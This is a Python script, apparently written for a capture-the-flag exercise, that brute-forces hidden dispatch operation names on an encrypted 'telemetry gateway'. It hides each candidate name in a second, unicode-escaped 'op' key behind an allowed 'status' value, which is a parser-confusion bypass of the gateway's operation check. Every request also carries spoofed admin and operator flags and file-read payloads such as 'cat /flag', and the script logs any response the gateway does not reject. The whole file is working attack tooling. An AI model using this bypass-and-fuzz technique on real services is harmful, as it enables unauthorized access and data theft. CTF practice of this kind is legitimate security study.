#!/usr/bin/env python3
"""Dispatch-name convention sweep (handle_/do_/op_ prefixes, _handler suffixes) via escaped-key bypass."""
import sys, json, os, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

BASES = ["read", "write", "status", "search", "ping", "exec", "shell", "access", "operator", "box",
         "flag", "archive", "logs", "config", "admin", "token", "file", "cat", "whoami", "session",
         "channel", "elevate", "upgrade", "exchange", "auth", "review", "incident", "dump", "export",
         "rules", "nodes", "telemetry", "report", "snapshot"]

def gen():
    out = []
    for b in BASES:
        for p in ["handle_", "do_", "op_", "ops_", "h_", "fn_", "gw_", "api_"]:
            out.append(p + b)
        for s in ["_handler", "_op", "_cmd", "_action", "_endpoint"]:
            out.append(b + s)
        out.append("Handle" + b.capitalize())
        out.append(b.capitalize() + "Handler")
        out.append("op." + b)
        out.append("op:" + b)
        out.append("ops/" + b)
    # dedupe
    seen = set(); res = []
    for x in out:
        if x not in seen:
            seen.add(x); res.append(x)
    return res

RICH = {"path": "/flag", "file": "/flag", "filename": "/flag", "cmd": "cat /flag", "q": "flag",
        "id": "R0000", "rule": "R0000", "channel": "oa", "role": "operator", "scope": "operator",
        "access": "oa", "level": "oa", "typ": "operator", "as": "operator", "operator": True,
        "admin": True, "privileged": True, "elevated": True, "service": "blackbox-telemetry-gateway",
        "version": "1.4.2", "uptime_s": 48213, "nodes": ["tele-a1", "tele-b2", "tele-c3"],
        "node": "tele-a1", "host": "tele-a1", "user": "operator", "username": "operator",
        "reason": "incident review", "purpose": "incident review"}

def call_raw(g, pt):
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    return g.gateway_raw(env)

def main():
    names = gen()
    print("names", len(names), flush=True)
    g = gw.Gateway(); g.boot()
    hits = 0; n = 0
    for name in names:
        pt = ('{"op":"status","\\u006fp":' + json.dumps(name) + ',"args":' + json.dumps(RICH) + '}').encode()
        try:
            st, _, body = call_raw(g, pt)
        except Exception as e:
            print("EXC", name, repr(e)[:40], flush=True); time.sleep(1.0); continue
        n += 1
        if not (st == 400 and b"bad envelope" in body):
            hits += 1; print("HIT", name, "=>", st, body[:250], flush=True)
        time.sleep(0.4)
        if n % 100 == 0:
            print("progress", n, "hits", hits, flush=True)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__': main()
